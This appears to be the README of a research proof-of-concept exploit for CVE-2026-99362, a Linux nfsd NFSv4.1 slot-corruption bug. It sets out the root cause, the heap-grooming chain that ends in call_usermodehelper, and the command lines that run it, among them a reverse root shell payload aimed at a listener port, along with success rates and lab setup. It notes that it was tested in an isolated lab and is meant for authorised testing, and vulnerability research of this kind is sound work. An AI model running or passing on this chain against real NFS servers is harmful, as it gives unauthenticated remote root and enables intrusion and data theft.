# NFS2ROOT — CVE-2026-99362

Research proof-of-concept for **CVE-2026-99362**, a memory-corruption bug in the
Linux kernel NFSv4.1 server (`fs/nfsd`).  It turns a single unauthenticated TCP
connection to `nfsd` (port 2049) into a root shell on the NFS server.

Tested against a Debian `5.10.0-46-cloud-amd64` nfsd in an isolated GNS3
cyberrange.  Use only on systems you own or are explicitly authorised to test.

## Result (2026-11-29)

**Remote-only root works.** `experiments/tf2_endgame2.py` (mode `endgame`)
turns NFSv4.1 traffic into `uid=0` on the server with **no kcore/kallsyms in
any decision**: the KASLR slide is voted from the leaked page (`r3x3`, 0 wrong
/ 6167 labelled windows), then gate / march / reclaim / forge / trigger are all
wire-only.

| Fact | Evidence |
| --- | --- |
| **5/5** end-to-end root runs, 5.1-6.3 s each, merged harness | `experiments/tf2_final_1.jsonl`, `experiments/tf2_merged2_{1..4}.jsonl` |
| 5/6 end-to-end root runs, 10-15 s each (pre-merge build) | `experiments/tf2_i{34,36,37,38,39}.log` |
| proof `uid=0 ... CapEff=000001ffffffffff` written by the UMH helper | i34/i39 `[ROOT] proof` |
| **no privilege needed**: harness as uid 1000, no sudo, ROOT in 8.8 s | `experiments/tf2_i40.{log,jsonl}` |
| **shell mode**: reverse root shell connects (`root@nfs2root-lab:/#`) | `experiments/tf2_i49_shell.evidence.txt`, `tf2_i59.{log,jsonl}` |
| **one-shot root command** works end to end (`/tmp/tf_cmd` -> `/srv/nfs/shared/out`) | `experiments/tf2_i58.{log,jsonl}` |

Two payload modes (`TF_PAYLOAD`):

* `id` (default) - the helper writes `/srv/nfs/shared/p`; the run is scored on it.
* `shell` - the helper also connects back an interactive **root** shell to the
  harness listener (`/tmp/tf_shell` picks host/port), and can run a
  attacker-supplied root command from `/tmp/tf_cmd` first.

Honest caveats:

* The shell currently lives ~0.1 s by default: the same trigger also trips
  `kernel BUG at lib/list_debug.c:59` in `nfsd4_conn_lost` and the oopsing
  thread dies holding `cl_lock`, so the only vCPU is lost.  The root command
  path (`/tmp/tf_cmd` -> `/srv/nfs/shared/out`) is usable today.  A longer-lived
  configuration (early control-transport close, drain, helper that never
  returns) was measured once, box alive >=120 s and `uid=0` shell, but it is
  not the default: `experiments/tf2_s3_findings.md`.
* The chain remains a heap/page-allocation lottery, but the dominant failure
  mode is fixed (see Stability below): the pre-fix build measured 5/6 on
  2026-11-28 and 0/4 on 2026-11-29 at host load ~365 (same code, same
  snapshot); the merged harness then measured **5/5 remote-only**.  Very high
  host load remains the main external risk.  With the slide forced
  (`TF_SLIDE_FORCE=0x3ac00000`) every phase up to the trigger reproduces
  (i48-i55).
* Cross-VM (attacker in another VM) is **not** solved: xv2 gets the right slide
  and then times out on an RPC while `laundromat_main` spins (inst-1).

Full write-up, measurements and reproduction: [`experiments/tf2_writeup.md`](experiments/tf2_writeup.md).

### Stability (2026-11-29 task force)

Three parallel agents (one lab instance each) removed the main sources of
variance; the consolidated numbers and evidence are in
[`experiments/tf2_stability_findings.md`](experiments/tf2_stability_findings.md).

* **Slide**: the victim's page+1 used to be a *free, all-zero* buddy page (the
  old groom never allocated it) - at host load ~365 that was 100% of victims
  and the 0/4 collapse.  Connecting 48 transports before `CREATE_SESSION` and
  keeping 96 unbound transports open turns it into a `filp` slab page (text
  pointers): per-victim acceptance **54% -> 84%**, and the endgame accepts the
  slide on the first victim.
* **Endgame**: a refused forge no longer aborts the run, and P+0x40 is freed
  in its own vehicle immediately before `name_S` (late-S); A/S are placed as
  implementer domains (single deterministic kmalloc-64 per request).  Remote
  runs: 10/10 ROOT before the S1/S2 merge, then the merged harness in
  `experiments/tf2_soak_final.jsonl`.
* **Post-trigger**: the `list_del` BUG is on the sibling conn C0 (its
  `prev` is P), not on P; closing the control transport early plus a
  non-returning helper keeps the box alive (>=120 s) with an interactive root
  shell.  One benign GPF and a latent client-reaper BUG remain.
* Warning for the lab: forced slides must match the *snapshot* (inst-3
  `0x25000000`, inst-4 `0x22200000` on 2026-11-29); a stale
  `TF_SLIDE_FORCE=0x3ac00000` makes every stage look ok and the trigger fault
  in an NX page.


## Root cause

`nfsd4_slot` keeps its cached-reply payload in a flexible array (`sl_data[]`)
that follows the credential (`svc_cred`), length, ops and flags fields.  A
crafted compound tag combined with a session `SEQUENCE` makes the reply-cache
copy land one byte early and overlap the *neighbouring* slot: the tag bytes are
written over `svc_cred`, `sl_datalen`, `sl_opcnt` and `sl_flags` of that slot.
The attacker therefore gets a slot whose cached-reply metadata is fully
controlled, while the session still believes the slot is valid.

## Primitives obtained

1. **Forged `svc_cred`** — arbitrary uid/gid/group_info and, more importantly,
   arbitrary `cr_principal`.
2. **Out-of-bounds heap read** — the forged `sl_datalen` is used by
   `nfsd4_replay_cache_entry()` (`xdr_encode_opaque_fixed(p, slot->sl_data,
   slot->sl_datalen)`), so replaying the corrupted slot returns **4096 bytes**
   (one XDR reserve, hard-capped at `PAGE_SIZE`) of adjacent kernel heap over
   the NFS connection.  With the 0xF60 target that is 0x59 bytes of the slot
   page plus 4007 bytes of the next physical page; `sl_datalen > 4096` is not
   usable (see Status).
3. **Arbitrary free** — destroying the owning session calls `free_svc_cred()`
   on every slot, i.e. `kfree(cr_principal)` for an attacker-chosen address.
4. **Controlled 64-byte `kmalloc-64` writes** — each `OPEN` in a compound
   allocates a filename buffer that is filled with 64 attacker bytes, which
   reclaims freed `kmalloc-64` chunks.

## Chain

```
EXCHANGE_ID -> CREATE_SESSION -> SEQUENCE -> PUTFH -> DESTROY_SESSION
            -> OPEN(filename = forged 64-byte layout) spray
            -> close the TCP connection
```

`struct nfsd4_conn` objects live in `kmalloc-64` and are registered in
`xprt->xpt_users`.  The exploit frees three adjacent conns (A, A+0x40, A+0x80),
reclaims them with the filename spray, and points A's `u_cb` at
`call_usermodehelper_exec_work()`.  When the transport is torn down,
`call_xpt_users()` calls that callback with the forged work item, and the NFS
server executes `/bin/sh -c 'id > /srv/nfs/shared/r'` as `root`.

## Usage

One entrypoint, `nfs2root.py`.  It is remote-only by default and delegates the
endgame to `experiments/tf2_endgame2.py` (single implementation, no fork):

```sh
./nfs2root.py <host>                       # remote-only root, proof file
./nfs2root.py <host> [port] [MODE]         # MODE: exploit (default), leak,
                                           #       trigger, slideonly, march,
                                           #       probe, bigwin
```

Endgame payload and knobs:

```sh
./nfs2root.py 10.0.3.50 exploit --payload shell --shell-port 4444
./nfs2root.py 10.0.3.50 exploit --retries 3 --pre 48 --filler 96 --warmup 1
./nfs2root.py 10.0.3.50 exploit --cmd 'id > /srv/nfs/shared/out'
```

Stage-1 primitive (forge a slot, leak kernel heap through it, or only sweep the
trigger):

```sh
./nfs2root.py 10.0.3.50 leak --slide 0x3aa00000 --spray 8
./nfs2root.py 10.0.3.50 trigger --cached 80 --cached 100
```

Instrumented runs (kcore/kallsyms scoring, forced slide) are explicitly
labelled and require root: `--kc [--slide-force truth|<hex>]`.  They never
feed a decision but they are **not** remote-only runs.

The legacy command lines keep working: `--ssh-user/--ssh-pass/--cleanup/
--no-oracle` are accepted and ignored with a warning, and `--leak` is an alias
for `MODE=leak`.  `./nfs2root.py --help` documents every flag.

The console is compact by default: one line per stage, then a final
`ROOT  id: uid=0(root) ...` block.  `--verbose` restores the per-mark debug
flood; the JSONL ledger is written either way.  When the attacker is not on
the server (e.g. host-side run through a port-forward), the proof is read back
over the NFS export instead of a local path.

## Test environment

The chain was developed against an isolated GNS3/QEMU lab node:

| Item | Value |
| --- | --- |
| Hypervisor | GNS3 2.x, QEMU `qemu-system-x86_64`, node `dvwp`, linked clone |
| Node | 12 vCPU (QEMU Virtual CPU 2.5+), 4096 MB RAM, virtio-net |
| Disk image | `debian-11-genericcloud-amd64-20230601-1398.qcow2` (scsi) |
| Guest | Debian GNU/Linux 11.11 (bullseye), hostname `debian` |
| Kernel | `5.10.0-46-cloud-amd64` (Debian `5.10.262-1`), nfsd loaded as a module |
| Userspace | nfs-kernel-server `1:1.3.4-6+deb11u1`, 8 nfsd threads |
| Protocol | NFSv3/v4.0/v4.1/v4.2 enabled, NFSv2 disabled |
| Network | `ens4` 10.100.200.13/24, gateway 10.100.200.1 |
| Exports | `/srv/nfs/shared *(rw,sync,no_subtree_check,no_root_squash,insecure)`, `/var/nfsshare *(ro,...)` |
| Hardening | KASLR on, SLUB, `SLAB_FREELIST_RANDOM=y`, `SLAB_FREELIST_HARDENED=y`, `HARDENED_USERCOPY=y`, `INIT_ON_ALLOC_DEFAULT_ON=y`, `MEMCG=y`/`MEMCG_KMEM=y`, no KASAN, no RANDSTRUCT |
| Caches | `kmalloc-64/96/192` and `kmalloc-rcl-*`; **no `kmalloc-cg-*`** (5.10 has no cgroup kmalloc caches) |

Kernel address discovery in the development build used SSH + `/proc/kallsyms`
(KASLR slide) and `/proc/kcore` (session/conn objects).  With the given kernel
the successful chain needed the KASLR slide, the addresses of three adjacent
`nfsd4_conn` objects and the real `xpt_users` links.

A reproducible version of this environment is in [`lab/`](lab/README.md): a
QEMU/KVM Debian 11 VM booting the same `5.10.0-46-cloud-amd64` kernel, with a
privileged LXC container serving the NFSv4.1 export (`./lab/lab.sh up`).

## Status

`nfs2root.py` replaces the two former root scripts.  The endgame it drives
needs no oracle at all:

* remote-only chain: **5/5** root runs with the merged harness, unprivileged
  attacker process (`experiments/tf2_final_1.jsonl`,
  `experiments/tf2_merged2_{1..4}.jsonl`); the pre-merge build measured 5/6
  (`experiments/STATUS.md`, `experiments/tf2_stability_findings.md`);
* KASLR slide: voted from one leaked page, `r3x3` (>=3 hits, best >= 3x the
  runner-up), 0 false accepts on 6167 labelled windows;
* payload: proof (`id`) or reverse root shell (`shell`);
* open items: post-trigger kernel cleanup (the shell is short-lived), cross-VM
  attacker, and the shot-to-shot reproducibility of the slide groom.

Historical negative results (what does *not* work, with measurements) are kept
in [`experiments/STATUS.md`](experiments/STATUS.md),
[`experiments/tf2_chain_findings.md`](experiments/tf2_chain_findings.md),
[`experiments/tf2_slide_findings.md`](experiments/tf2_slide_findings.md) and
[`experiments/tf2_page1_findings.md`](experiments/tf2_page1_findings.md).

## Files

* `nfs2root.py` — the unified entrypoint: exploit / leak / trigger / debug
  modes, one CLI, remote-only by default.
* `experiments/tf2_endgame2.py` — the remote-only endgame it drives (payload
  modes, groom, late-S/forge retry).
* `experiments/legacy/nfs2root_final.py`, `experiments/legacy/nfs2root_poc.py`
  — the former root scripts, archived for the historical experiment drivers
  that still import them.  New work uses `nfs2root.py`.
* `experiments/tf2_payload.sh` — helper script installed as
  `/srv/nfs/shared/x` (proof, one-shot root command, reverse shell).
* `experiments/tf2_drive.sh` — unprivileged run driver (inst-1 only).
* `experiments/tf2_slide.py`, `experiments/slide2.py` — wire-only slide voter.

## References

* CVE-2026-99362 — Linux `nfsd` NFSv4.1 session slot credential/reply-cache
  corruption.
